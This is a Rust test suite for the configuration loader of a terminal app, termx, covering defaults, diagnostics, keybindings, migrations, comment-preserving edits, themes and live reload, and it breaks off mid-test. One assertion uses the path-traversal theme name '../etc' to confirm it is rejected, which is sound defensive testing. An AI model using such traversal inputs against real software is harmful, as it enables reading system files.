use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::json;

use super::load::{Migration, parse_config_with, parse_theme};
use super::schema::{CursorStyle, OptionAsMeta, Renderer};
use super::service::Debouncer;
use super::*;

const MAC: Platform = Platform::Macos;

fn repository() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

fn errors(parsed: &load::Parsed) -> Vec<&Diagnostic> {
    parsed.diagnostics.iter().filter(|d| d.is_error()).collect()
}

fn warnings(parsed: &load::Parsed) -> Vec<&Diagnostic> {
    parsed
        .diagnostics
        .iter()
        .filter(|d| !d.is_error())
        .collect()
}

fn folder() -> (tempfile::TempDir, ConfigPaths) {
    let dir = tempfile::tempdir().unwrap();
    let paths = ConfigPaths::new(dir.path().join("termx"));
    (dir, paths)
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

// --- Defaults -------------------------------------------------------------

#[test]
fn the_defaults_are_the_taste_of_termx() {
    let config = Config::default();
    assert_eq!(config.version, CURRENT_VERSION);
    assert_eq!(config.theme, "termx-dark");
    assert_eq!(config.font.family, "");
    assert!((config.font.size - 14.0).abs() < f64::EPSILON);
    assert!((config.font.line_height - 1.0).abs() < f64::EPSILON);
    assert_eq!(config.terminal.scrollback, 10_000);
    assert_eq!(config.terminal.renderer, Renderer::Auto);
    assert_eq!(config.terminal.option_as_meta, OptionAsMeta::Left);
    assert_eq!(config.terminal.cursor_style, CursorStyle::Block);
    assert!(!config.terminal.cursor_blink);
    assert!(!config.terminal.copy_on_select);
    assert!(config.terminal.osc52_write);
    assert!(config.shell.program.is_empty() && config.shell.args.is_empty());
    assert!(config.editor.command.is_empty());
    assert!(config.preview.hover);
    assert_eq!(config.preview.hover_delay_ms, 350);
    let alerts = &config.alerts;
    assert!(alerts.waiting_notify && alerts.waiting_badge && !alerts.waiting_sound);
    assert!(!alerts.done_notify && alerts.done_badge && !alerts.done_sound);
    assert!(alerts.error_notify && alerts.error_badge && !alerts.error_sound);
    assert_eq!(alerts.sound_volume, 60);
    assert_eq!((config.sidebar.width, config.sidebar.visible), (280, true));
    assert_eq!(config.sidebar.agent, schema::SidebarAgent::Name);
    assert_eq!(config.log.level, schema::LogLevelSetting::Info);
    assert_eq!(config.sessions.kill_grace_ms, 3000);
    assert!(config.keybindings.0.is_empty());
}

#[test]
fn no_file_and_an_empty_file_are_the_defaults() {
    let (_dir, paths) = folder();
    let outcome = load(&paths, MAC);
    assert!(!outcome.file_exists);
    assert!(outcome.diagnostics.is_empty());
    assert_eq!(outcome.effective.unwrap(), Effective::defaults(MAC));

    let parsed = parse_config("", MAC);
    assert_eq!(parsed.config, Some(Config::default()));
}

#[test]
fn the_default_file_documents_every_option_and_reads_as_the_defaults() {
    for platform in Platform::ALL {
        let text = default_file(platform);
        let parsed = parse_config(&text, platform);
        assert_eq!(parsed.diagnostics, vec![], "{platform:?}");
        assert_eq!(parsed.config, Some(Config::default()));
        for key in [
            "theme",
            "family",
            "size",
            "line_height",
            "scrollback",
            "renderer",
            "option_as_meta",
            "cursor_style",
            "cursor_blink",
            "copy_on_select",
            "osc52_write",
            "program",
            "args",
            "command",
            "hover",
            "hover_delay_ms",
            "waiting_notify",
            "done_badge",
            "error_sound",
            "sound_volume",
            "width",
            "visible",
            "level",
            "kill_grace_ms",
        ] {
            assert!(
                text.contains(&format!("# {key} = ")),
                "{key} is not in the default file"
            );
        }
        for action in keys::ACTIONS {
            assert!(
                text.contains(&format!("# {} = ", action.key)),
                "{}",
                action.key
            );
        }
        // Uncommenting any line gives a valid file.
        let uncommented: String = text
            .lines()
            .map(|line| match line.strip_prefix("# ") {
                Some(rest)
                    if rest.split_once(" = ").is_some_and(|(key, _)| {
                        key.bytes()
                            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
                    }) =>
                {
                    rest
                }
                _ => line,
            })
            .collect::<Vec<_>>()
            .join("\n");
        let parsed = parse_config(&uncommented, platform);
        assert_eq!(errors(&parsed), Vec::<&Diagnostic>::new(), "{uncommented}");
    }
}

#[test]
fn values_of_the_file_override_the_defaults() {
    let parsed = parse_config(
        "theme = \"termx-light\"\n[font]\nsize = 16\nline_height = 1.2\n[terminal]\nrenderer = \"dom\"\n",
        MAC,
    );
    let config = parsed.config.unwrap();
    assert_eq!(config.theme, "termx-light");
    assert!((config.font.size - 16.0).abs() < f64::EPSILON);
    assert_eq!(config.terminal.renderer, Renderer::Dom);
    assert_eq!(config.font.family, "");
    assert_eq!(get_value(&config, "font.size"), Some(json!(16.0)));
    assert_eq!(get_value(&config, "terminal.renderer"), Some(json!("dom")));
    assert_eq!(get_value(&config, "font.nope"), None);
}

// --- Errors ---------------------------------------------------------------

#[test]
fn a_syntax_error_has_its_line_and_column() {
    let parsed = parse_config("[font]\nsize = 14\nfamily = \"Menlo\n", MAC);
    assert!(parsed.config.is_none());
    let errors = errors(&parsed);
    assert_eq!(errors.len(), 1);
    assert_eq!(errors[0].kind, DiagnosticKind::Syntax);
    assert_eq!(errors[0].line, Some(3));
    assert!(errors[0].column.is_some());
    assert!(
        errors[0].to_string().starts_with("config.toml:3:"),
        "{}",
        errors[0]
    );
}

#[test]
fn the_preview_on_hover_is_read_and_its_delay_bounded() {
    let parsed = parse_config("[preview]\nhover = false\nhover_delay_ms = 800\n", MAC);
    assert_eq!(parsed.diagnostics, vec![]);
    let config = parsed.config.unwrap();
    assert!(!config.preview.hover);
    assert_eq!(config.preview.hover_delay_ms, 800);
    assert_eq!(get_value(&config, "preview.hover"), Some(false.into()));

    let parsed = parse_config("[preview]\nhover = \"yes\"\nhover_delay_ms = 20\n", MAC);
    assert!(parsed.config.is_none());
    let messages: Vec<(Option<&str>, &str)> = errors(&parsed)
        .iter()
        .map(|d| (d.key.as_deref(), d.message.as_str()))
        .collect();
    assert!(
        messages.iter().any(
            |(key, message)| *key == Some("preview.hover") && message.contains("true or false")
        ),
        "{messages:#?}"
    );
    assert!(
        messages
            .iter()
            .any(|(key, message)| *key == Some("preview.hover_delay_ms")
                && message.contains("a whole number from 100 to 3000")),
        "{messages:#?}"
    );

    // A tool acting for the user may change it: it runs nothing.
    assert!(!requires_user("preview.hover"));
    assert!(!requires_user("preview.hover_delay_ms"));
}

#[test]
fn every_wrong_value_is_reported_with_its_key_and_what_was_expected() {
    let text = "[font]\nsize = \"big\"\nline_height = 9\n[terminal]\nrenderer = \"canvas\"\ncursor_blink = 1\n[sidebar]\nwidth = 10\n[shell]\nargs = [1]\n";
    let parsed = parse_config(text, MAC);
    assert!(parsed.config.is_none());
    type Found<'a> = (Option<&'a str>, Option<u32>, Option<u32>, &'a str);
    let found: Vec<Found<'_>> = errors(&parsed)
        .iter()
        .map(|d| (d.key.as_deref(), d.line, d.column, d.message.as_str()))
        .collect();
    let expect = |key: &str, line: u32, column: u32, says: &str| {
        assert!(
            found.iter().any(|(k, l, c, m)| *k == Some(key)
                && *l == Some(line)
                && *c == Some(column)
                && m.contains(says)),
            "{key}:{line}:{column} {says:?} in {found:#?}"
        );
    };
    expect(
        "font.size",
        2,
        8,
        "expected a number from 6 to 72, found the string \"big\"",
    );
    expect("font.line_height", 3, 15, "from 0.8 to 3");
    expect(
        "terminal.renderer",
        5,
        12,
        "one of \"auto\", \"webgl\", \"dom\"",
    );
    expect("terminal.cursor_blink", 6, 16, "true or false, found 1");
    expect("sidebar.width", 8, 9, "a whole number from 200 to 520");
    expect("shell.args", 10, 8, "a list of strings");
    assert_eq!(found.len(), 6);
}

#[test]
fn the_agent_of_a_session_is_shown_by_name_by_its_mark_or_not_at_all() {
    for (value, expected) in [
        ("off", schema::SidebarAgent::Off),
        ("name", schema::SidebarAgent::Name),
        ("logo", schema::SidebarAgent::Logo),
    ] {
        let parsed = parse_config(&format!("[sidebar]\nagent = \"{value}\"\n"), MAC);
        assert_eq!(parsed.config.unwrap().sidebar.agent, expected, "{value}");
    }
    let parsed = parse_config("[sidebar]\nagent = \"icon\"\n", MAC);
    assert!(parsed.config.is_none());
    assert!(
        errors(&parsed)
            .iter()
            .any(|d| d.key.as_deref() == Some("sidebar.agent")
                && d.message.contains("one of \"off\", \"name\", \"logo\"")),
        "{:#?}",
        errors(&parsed)
    );
    // The schema the settings screen draws from has the three choices.
    let schema = super::load::config_schema();
    let choices: Vec<&str> = schema["$defs"]["SidebarAgent"]["oneOf"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|choice| choice["const"].as_str())
        .collect();
    assert_eq!(choices, ["off", "name", "logo"]);
    assert_eq!(
        schema["$defs"]["Sidebar"]["properties"]["agent"]["default"],
        "name"
    );
}

#[test]
fn unknown_keys_are_warnings_with_the_key_that_was_meant() {
    let text = "thme = \"x\"\n[font]\nszie = 15\nligatures = true\n[terminal]\nsize = 3\n[fnot]\nsize = 1\n[keybindings]\nnew_sesion = \"cmd+shift+y\"\n";
    let parsed = parse_config(text, MAC);
    assert!(errors(&parsed).is_empty(), "{:?}", parsed.diagnostics);
    assert_eq!(parsed.config.clone().unwrap(), Config::default());
    let warnings: Vec<(String, String)> = warnings(&parsed)
        .iter()
        .map(|d| (d.key.clone().unwrap_or_default(), d.message.clone()))
        .collect();
    let says = |key: &str, text: &str| {
        assert!(
            warnings.iter().any(|(k, m)| k == key && m.contains(text)),
            "{key}: {text:?} in {warnings:#?}"
        );
    };
    says("thme", "Did you mean \"theme\"?");
    says("font.szie", "Did you mean \"font.size\"?");
    says("font.ligatures", "not supported");
    says("terminal.size", "Did you mean \"font.size\"?");
    says("fnot", "Did you mean \"font\"?");
    says(
        "keybindings.new_sesion",
        "Did you mean \"keybindings.new_session\"?",
    );
    assert_eq!(
        warnings[0].1.split(':').next(),
        Some("termx has no option \"thme\"")
    );
    let first = parsed
        .diagnostics
        .iter()
        .find(|d| d.key.as_deref() == Some("font.szie"))
        .unwrap();
    assert_eq!((first.line, first.column), (Some(3), Some(1)));
}

#[test]
fn keybindings_are_checked_in_the_file() {
    let text = "[keybindings]\nnew_session = \"ctrl+r\"\nsplit_down = \"cmd+d\"\nclose_pane = \"cmd+hyper+w\"\ntoggle_sidebar = { macos = \"cmd+b\", windows = \"alt+b\" }\nopen_settings = 3\n";
    let parsed = parse_config(text, MAC);
    let errors = errors(&parsed);
    let has = |key: &str, line: u32, says: &str| {
        assert!(
            errors.iter().any(|d| d.key.as_deref() == Some(key)
                && d.line == Some(line)
                && d.message.contains(says)),
            "{key}:{line} {says:?} in {errors:#?}"
        );
    };
    // The type is checked first: then nothing else.
    has("keybindings.open_settings", 6, "expected a string");
    let parsed = parse_config(&text.replace("open_settings = 3\n", ""), MAC);
    let errors: Vec<&Diagnostic> = parsed.diagnostics.iter().filter(|d| d.is_error()).collect();
    let has = |key: &str, line: u32, says: &str| {
        assert!(
            errors.iter().any(|d| d.key.as_deref() == Some(key)
                && d.line == Some(line)
                && d.message.contains(says)),
            "{key}:{line} {says:?} in {errors:#?}"
        );
    };
    has(
        "keybindings.new_session",
        2,
        "kept for the program in the terminal",
    );
    has("keybindings.close_pane", 4, "not a modifier");
    has(
        "keybindings.toggle_sidebar.windows",
        5,
        "kept for the program in the terminal",
    );
    assert_eq!(errors.len(), 3);
    // A chord of the file wins over a default, which is left without a key.
    assert!(
        parsed.diagnostics.iter().any(|d| !d.is_error()
            && d.key.as_deref() == Some("keybindings.split_right")
            && d.message.contains("bound to split_down")),
        "{:#?}",
        parsed.diagnostics
    );
}

#[test]
fn a_binding_table_takes_only_platforms() {
    let parsed = parse_config("[keybindings]\nnew_session = { mac = \"cmd+t\" }\n", MAC);
    assert!(
        errors(&parsed)[0].message.contains("expected"),
        "{:?}",
        parsed.diagnostics
    );
}

#[test]
fn the_effective_bindings_are_by_command_for_the_platform() {
    let (_dir, paths) = folder();
    write(
        &paths.file(),
        "[keybindings]\nsplit_right = \"none\"\nnew_session = \"cmd+alt+y\"\n",
    );
    let effective = load(&paths, MAC).effective.unwrap();
    assert_eq!(effective.keybindings["splitRight"], None);
    assert_eq!(
        effective.keybindings["newSession"].as_ref().unwrap().code,
        "KeyY"
    );
    assert!(effective.keybindings["newSession"].as_ref().unwrap().alt);
    assert_eq!(effective.keybindings.len(), keys::ACTIONS.len());
}

#[test]
fn the_shell_must_be_an_absolute_path() {
    let parsed = parse_config("[shell]\nprogram = \"zsh\"\n", MAC);
    assert_eq!(errors(&parsed)[0].key.as_deref(), Some("shell.program"));
    let missing = if cfg!(windows) {
        "C:\\nope\\shell.exe"
    } else {
        "/nope/shell"
    };
    let parsed = parse_config(&format!("[shell]\nprogram = '{missing}'\n"), MAC);
    assert!(parsed.config.is_some());
    assert!(warnings(&parsed)[0].message.contains("does not exist"));
}

#[test]
fn a_newer_version_is_read_with_a_warning() {
    let parsed = parse_config("version = 7\n", MAC);
    assert!(parsed.config.is_some());
    assert_eq!(warnings(&parsed)[0].kind, DiagnosticKind::Version);
    assert_eq!(
        errors(&parse_config("version = 0\n", MAC))[0]
            .key
            .as_deref(),
        Some("version")
    );
}

// --- Migration -------------------------------------------------------------

fn rename_font_size(doc: &mut toml_edit::DocumentMut) {
    if let Some(size) = doc.remove("font_size") {
        doc["font"]["size"] = size;
    }
}

#[test]
fn an_older_format_is_migrated_step_by_step() {
    let migrations = [
        Migration {
            from: 1,
            describe: "font_size becomes font.size",
            apply: rename_font_size,
        },
        Migration {
            from: 2,
            describe: "nothing",
            apply: |doc| {
                doc["theme"] = toml_edit::value("termx-light");
            },
        },
    ];
    let parsed = parse_config_with("version = 1\nfont_size = 18\n", MAC, &migrations, 3);
    assert_eq!(parsed.migrated_from, Some(1));
    // The version 3 the test pretends to be is newer than the real one.
    let config = parsed.config.unwrap();
    assert!((config.font.size - 18.0).abs() < f64::EPSILON);
    assert_eq!(config.theme, "termx-light");
    assert_eq!(config.version, 3);

    // A current file is left alone; one without a version is current.
    assert_eq!(
        parse_config_with("version = 3\n", MAC, &migrations, 3).migrated_from,
        None
    );
    assert_eq!(
        parse_config_with("", MAC, &migrations, 3).migrated_from,
        None
    );

    // A version no migration reads is an error.
    let parsed = parse_config_with("version = 1\n", MAC, &migrations[1..], 3);
    assert!(errors(&parsed)[0].message.contains("cannot read version 1"));
}

// --- Deprecated keys ---------------------------------------------------------

#[test]
fn the_notification_keys_of_termx_0_1_are_read_as_alerts() {
    // "Notify when a session needs me" off, "also when done" on.
    let text = "[font]\nsize = 15\n\n[notifications]\nenabled = false\non_done = true\n";
    let parsed = parse_config(text, MAC);
    assert!(errors(&parsed).is_empty(), "{:?}", parsed.diagnostics);
    let alerts = parsed.config.clone().unwrap().alerts;
    assert!(!alerts.waiting_notify);
    // "Also when done" covered the sessions that failed.
    assert!(alerts.done_notify && alerts.error_notify);
    // What they did not cover keeps its default.
    assert!(alerts.waiting_badge && alerts.done_badge && alerts.error_badge);
    assert!(!alerts.waiting_sound);

    let warned = warnings(&parsed);
    assert_eq!(warned.len(), 2, "{warned:?}");
    assert_eq!(warned[0].kind, DiagnosticKind::Deprecated);
    assert_eq!(warned[0].key.as_deref(), Some("notifications.enabled"));
    assert_eq!(warned[0].line, Some(5));
    assert!(warned[0].message.contains("alerts.waiting_notify"));
    assert_eq!(warned[1].key.as_deref(), Some("notifications.on_done"));
    assert!(
        warned[1]
            .message
            .contains("alerts.done_notify and alerts.error_notify")
    );
}

#[test]
fn a_new_key_wins_over_the_deprecated_one() {
    let text = "[notifications]\non_done = false\n\n[alerts]\nerror_notify = true\n";
    let alerts = parse_config(text, MAC).config.unwrap().alerts;
    assert!(!alerts.done_notify);
    assert!(alerts.error_notify);
    // Only the defaults when nothing old is set.
    assert_eq!(
        parse_config("", MAC).config.unwrap().alerts,
        schema::Alerts::default()
    );
}

#[test]
fn a_deprecated_key_must_still_be_a_boolean_and_its_section_holds_nothing_else() {
    let parsed = parse_config("[notifications]\nenabled = \"yes\"\n", MAC);
    assert_eq!(
        errors(&parsed)[0].key.as_deref(),
        Some("notifications.enabled")
    );
    let parsed = parse_config("[notifications]\nsound = true\n", MAC);
    assert!(parsed.config.is_some());
    assert_eq!(warnings(&parsed)[0].kind, DiagnosticKind::UnknownKey);
}

#[test]
fn a_change_from_termx_moves_the_deprecated_keys_and_old_tools_still_work() {
    let text = "# Mine.\n[notifications]\n# Meetings all day.\nenabled = false # quiet\n\n# Tell me.\non_done = true\n";
    let changed = apply_to_text(
        text,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(16),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(!changed.contains("[notifications]"), "{changed}");
    // The comments above a key and after its value go with it.
    assert!(
        changed.contains("# Meetings all day.\nwaiting_notify = false # quiet\n"),
        "{changed}"
    );
    assert!(
        changed.contains("# Tell me.\ndone_notify = true\n"),
        "{changed}"
    );
    // The second key that replaces one is plain.
    assert!(changed.contains("\nerror_notify = true\n"), "{changed}");
    assert_eq!(changed.matches("# Tell me.").count(), 1, "{changed}");
    assert!(changed.contains("# Mine.\n"), "{changed}");
    let parsed = parse_config(&changed, MAC);
    assert!(parsed.diagnostics.is_empty(), "{:?}", parsed.diagnostics);
    let alerts = parsed.config.unwrap().alerts;
    assert!(!alerts.waiting_notify && alerts.done_notify && alerts.error_notify);

    // A tool that knows only the old key sets the new ones.
    let changed = apply_to_text(
        "",
        &[PatchOp::Set {
            key: "notifications.on_done".into(),
            value: json!(false),
        }],
        MAC,
        Caller::Tool,
    )
    .unwrap();
    let alerts = parse_config(&changed, MAC).config.unwrap().alerts;
    assert!(!alerts.done_notify && !alerts.error_notify);
}

#[test]
fn a_deprecated_key_reads_as_the_key_that_replaced_it() {
    let config = parse_config(
        "[alerts]\nwaiting_notify = false\ndone_notify = true\n",
        MAC,
    )
    .config
    .unwrap();
    assert_eq!(
        get_value(&config, "notifications.enabled"),
        Some(json!(false))
    );
    assert_eq!(
        get_value(&config, "notifications.on_done"),
        Some(json!(true))
    );
    assert_eq!(
        get_value(&config, "notifications"),
        Some(json!({ "enabled": false, "on_done": true }))
    );
    assert_eq!(get_value(&config, "notifications.nope"), None);
    assert_eq!(get_value(&config, "nope"), None);
}

// --- Writing ------------------------------------------------------------------

const COMMENTED: &str = "# My termx.\r\n\
version = 1\r\n\
\r\n\
# I like it big.\r\n\
[font]\r\n\
family = 'Iosevka'   # the best one\r\n\
size = 15 # points\r\n\
\r\n\
[terminal]\r\n\
# Ten thousand is not enough.\r\n\
scrollback = 50_000\r\n\
cursor_blink = true\r\n";

#[test]
fn a_change_touches_only_its_value() {
    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(16),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(
        changed,
        COMMENTED.replace("size = 15 # points", "size = 16 # points")
    );

    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Set {
            key: "font.family".into(),
            value: json!("MesloLGS NF"),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(
        changed,
        COMMENTED.replace("family = 'Iosevka'", "family = \"MesloLGS NF\"")
    );
}

#[test]
fn a_new_key_goes_at_the_end_of_its_table_and_the_rest_stays() {
    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Set {
            key: "terminal.renderer".into(),
            value: json!("dom"),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(
        changed,
        COMMENTED.replace(
            "cursor_blink = true\r\n",
            "cursor_blink = true\r\nrenderer = \"dom\"\r\n"
        )
    );

    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Set {
            key: "sidebar.width".into(),
            value: json!(300),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(changed.starts_with(COMMENTED), "{changed}");
    assert!(
        changed.ends_with("[sidebar]\r\nwidth = 300\r\n"),
        "{changed}"
    );

    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Set {
            key: "theme".into(),
            value: json!("system"),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(
        changed.contains("version = 1\r\ntheme = \"system\"\r\n"),
        "{changed}"
    );
    assert_eq!(changed.replace("theme = \"system\"\r\n", ""), COMMENTED);
}

#[test]
fn removing_a_key_takes_its_line_and_keeps_the_comments_above() {
    let changed = apply_to_text(
        COMMENTED,
        &[PatchOp::Unset {
            key: "terminal.scrollback".into(),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(changed, COMMENTED.replace("scrollback = 50_000\r\n", ""));
    // Removing what is not there changes nothing.
    let same = apply_to_text(
        COMMENTED,
        &[PatchOp::Unset {
            key: "log.level".into(),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(same, COMMENTED);
}

#[test]
fn dotted_keys_and_inline_tables_are_changed_where_they_are() {
    let dotted = "font.size = 15\nfont.family = \"Menlo\"\n";
    let changed = apply_to_text(
        dotted,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(17),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(changed, "font.size = 17\nfont.family = \"Menlo\"\n");
    let changed = apply_to_text(
        dotted,
        &[PatchOp::Unset {
            key: "font.size".into(),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(changed, "font.family = \"Menlo\"\n");

    let inline = "font = { size = 15, family = \"Menlo\" }\n";
    let changed = apply_to_text(
        inline,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(17),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(changed, "font = { size = 17, family = \"Menlo\" }\n");
    let changed = apply_to_text(
        inline,
        &[PatchOp::Unset {
            key: "font.size".into(),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(
        parse_config(&changed, MAC).config.unwrap().font.family == "Menlo",
        "{changed}"
    );
    assert!(!changed.contains("size"), "{changed}");
}

#[test]
fn a_key_binding_is_written_as_a_chord_or_a_table() {
    let changed = apply_to_text(
        "",
        &[
            PatchOp::Set {
                key: "keybindings.split_right".into(),
                value: json!("none"),
            },
            PatchOp::Set {
                key: "keybindings.new_session".into(),
                value: json!("cmd+d"),
            },
            PatchOp::Set {
                key: "keybindings.close_pane".into(),
                value: json!({ "macos": "cmd+alt+w" }),
            },
        ],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert_eq!(
        changed,
        "[keybindings]\nsplit_right = \"none\"\nnew_session = \"cmd+d\"\nclose_pane = { macos = \"cmd+alt+w\" }\n"
    );
}

#[test]
fn a_change_that_would_break_the_file_is_refused() {
    for (op, says) in [
        (
            PatchOp::Set {
                key: "font.size".into(),
                value: json!(200),
            },
            "from 6 to 72",
        ),
        (
            PatchOp::Set {
                key: "font.size".into(),
                value: json!("big"),
            },
            "expected a number",
        ),
        (
            PatchOp::Set {
                key: "fnot.size".into(),
                value: json!(1),
            },
            "no option",
        ),
        (
            PatchOp::Set {
                key: "font".into(),
                value: json!(1),
            },
            "no option",
        ),
        (
            PatchOp::Set {
                key: "keybindings.new_session".into(),
                value: json!("ctrl+c"),
            },
            "kept for the program",
        ),
        (
            PatchOp::Set {
                key: "keybindings.new_session".into(),
                value: json!("cmd+d"),
            },
            "already bound",
        ),
        (
            PatchOp::Set {
                key: "keybindings.nope".into(),
                value: json!("cmd+y"),
            },
            "no option",
        ),
        (
            PatchOp::Set {
                key: "font.size".into(),
                value: json!(null),
            },
            "null",
        ),
    ] {
        let problems =
            apply_to_text(COMMENTED, std::slice::from_ref(&op), MAC, Caller::User).unwrap_err();
        assert!(
            problems.iter().any(|p| p.message.contains(says)),
            "{op:?}: {problems:?}"
        );
    }
}

#[test]
fn applying_a_patch_creates_the_documented_file_and_writes_atomically() {
    let (_dir, paths) = folder();
    let applied = apply_patch(
        &paths,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(13),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(applied.created);
    let text = std::fs::read_to_string(paths.file()).unwrap();
    assert!(text.starts_with("# The configuration of termx."), "{text}");
    assert!(text.contains("[font]\nsize = 13\n"), "{text}");
    assert!((load(&paths, MAC).effective.unwrap().config.font.size - 13.0).abs() < f64::EPSILON);
    // Nothing else is left in the folder.
    let names: Vec<_> = std::fs::read_dir(paths.dir())
        .unwrap()
        .map(|e| e.unwrap().file_name())
        .collect();
    assert_eq!(names, vec![std::ffi::OsString::from("config.toml")]);

    let refused = apply_patch(
        &paths,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(1),
        }],
        MAC,
        Caller::User,
    );
    assert!(matches!(refused, Err(PatchError::Invalid(_))));
    assert_eq!(std::fs::read_to_string(paths.file()).unwrap(), text);
}

#[cfg(unix)]
#[test]
fn a_linked_file_stays_a_link() {
    let (dir, paths) = folder();
    let real = dir.path().join("dotfiles").join("termx.toml");
    write(&real, "[font]\nsize = 15\n");
    std::fs::create_dir_all(paths.dir()).unwrap();
    std::os::unix::fs::symlink(&real, paths.file()).unwrap();
    apply_patch(
        &paths,
        &[PatchOp::Set {
            key: "font.size".into(),
            value: json!(16),
        }],
        MAC,
        Caller::User,
    )
    .unwrap();
    assert!(
        std::fs::symlink_metadata(paths.file())
            .unwrap()
            .file_type()
            .is_symlink()
    );
    assert_eq!(
        std::fs::read_to_string(&real).unwrap(),
        "[font]\nsize = 16\n"
    );
}

// --- Themes -------------------------------------------------------------------

#[test]
fn a_theme_of_the_themes_folder_is_used_over_its_base() {
    let (_dir, paths) = folder();
    write(&paths.file(), "theme = \"mine\"\n");
    write(
        &paths.theme_file("mine"),
        "name = \"Mine\"\nappearance = \"light\"\n[ui]\naccent = \"#0050A0\"\n[terminal]\nred = \"#b00\"\n",
    );
    let outcome = load(&paths, MAC);
    assert_eq!(outcome.diagnostics, vec![]);
    let themes = outcome.effective.unwrap().themes;
    assert!(!themes.follow_system);
    assert_eq!(themes.dark.name, "Mine");
    assert_eq!(themes.dark.ui.accent, "#0050a0");
    assert_eq!(themes.dark.terminal.red, "#bb0000");
    assert_eq!(
        themes.dark.ui.bg,
        theme::builtin("termx-light").unwrap().ui.bg
    );
    assert!(outcome.files.contains(&paths.theme_file("mine")));

    let listed: Vec<String> = list_themes(&paths).into_iter().map(|t| t.id).collect();
    assert_eq!(listed, ["termx-dark", "termx-light", "mine"]);
}

#[test]
fn system_follows_the_appearance_with_the_built_in_themes() {
    let themes = parse_and_load("theme = \"system\"\n")
        .effective
        .unwrap()
        .themes;
    assert!(themes.follow_system);
    assert_eq!(themes.dark.id, "termx-dark");
    assert_eq!(themes.light.id, "termx-light");
}

fn parse_and_load(text: &str) -> Outcome {
    let (_dir, paths) = folder();
    write(&paths.file(), text);
    load(&paths, MAC)
}

#[test]
fn a_missing_theme_is_an_error_that_lists_the_themes() {
    let outcome = parse_and_load("theme = \"solarized\"\n");
    assert!(outcome.effective.is_none());
    let message = &outcome.diagnostics[0].message;
    assert!(message.contains("no theme \"solarized\""), "{message}");
    assert!(message.contains("termx-dark, termx-light"), "{message}");
    assert!(parse_config("theme = \"../etc\"\n", MAC).config.is_none());
}

#[test]
fn colours_of_a_theme_are_checked_with_their_position() {
    let (theme, diagnostics) = parse_theme(
        "bad",
        "[ui]\naccent = \"blue\"\nbg = \"#00000080\"\n[terminal]\nredd = \"#fff\"\n",
    );
    assert!(theme.is_none());
    let accent = diagnostics
        .iter()
        .find(|d| d.key.as_deref() == Some("ui.accent"))
        .unwrap();
    assert_eq!((accent.line, accent.column), (Some(2), Some(10)));
    assert_eq!(accent.file, "themes/bad.toml");
    assert!(
        diagnostics
            .iter()
            .any(|d| d.key.as_deref() == Some("ui.bg") && d.message.contains("alpha"))
    );
    assert!(
        diagnostics
            .iter()
            .any(|d| d.key.as_deref() == Some("terminal.redd")
                && d.message.contains("Did you mean \"terminal.red\"?"))
    );
}

#[test]
fn a_theme_below_the_contrast_rules_is_used_with_warnings() {
    let (theme, diagnostics) = parse_theme("dim", "[ui]\ntext_muted = \"#333333\"\n");
    assert!(theme.is_some());
    let warning = diagnostics
        .iter()
        .find(|d| d.key.as_deref() == Some("ui.text_muted"))
        .unwrap();
    assert_eq!(warning.kind, DiagnosticKind::Contrast);
    assert_eq!(warning.severity, Severity::Warning);
    assert_eq!(warning.line, Some(2));
    assert!(
        warning.message.contains("below 4.5:1"),
        "{}",
        warning.message
    );
}

// --- The live configuration ---------------------------------------------------

#[test]
fn a_bad_edit_keeps_the_last_good_configuration() {
    let (_dir, paths) = folder();
    write(&paths.file(), "[font]\nsize = 16\n");
    let service = ConfigService::open(paths.clone(), MAC);
    let seen = Arc::new(Mutex::new(Vec::new()));
    let recorder = Arc::clone(&seen);
    service.subscribe(move |snapshot| recorder.lock().unwrap().push(snapshot.generation));

    let good = service.snapshot();
    assert!(good.errors.is_empty());
    assert!((good.effective.config.font.size - 16.0).abs() < f64::EPSILON);
    assert_eq!(good.set_keys, ["font.size"]);

    write(&paths.file(), "[font]\nsize = 160\n");
    let bad = service.reload();
    assert_eq!(bad.errors.len(), 1);
    assert_eq!(bad.errors[0].line, Some(2));
    assert_eq!(
        bad.effective, good.effective,
        "the last good configuration stays"
    );

    write(&paths.file(), "[font]\nsize = 18\n");
    let fixed = service.reload();
    assert!(fixed.errors.is_empty());
    assert!((fixed.effective.config.font.size - 18.0).abs() < f64::EPSILON);
    // Reading the same thing again tells nobody.
    service.reload();
    assert_eq!(
        *seen.lock().unwrap(),
        [good.generation + 1, good.generation + 2]
    );
}

#[test]
fn an_invalid_file_at_start_is_the_defaults_with_its_errors() {
    let (_dir, paths) = folder();
    write(&paths.file(), "[font\n");
    let snapshot = ConfigService::open(paths, MAC).snapshot();
    assert_eq!(*snapshot.effective, Effective::defaults(MAC));
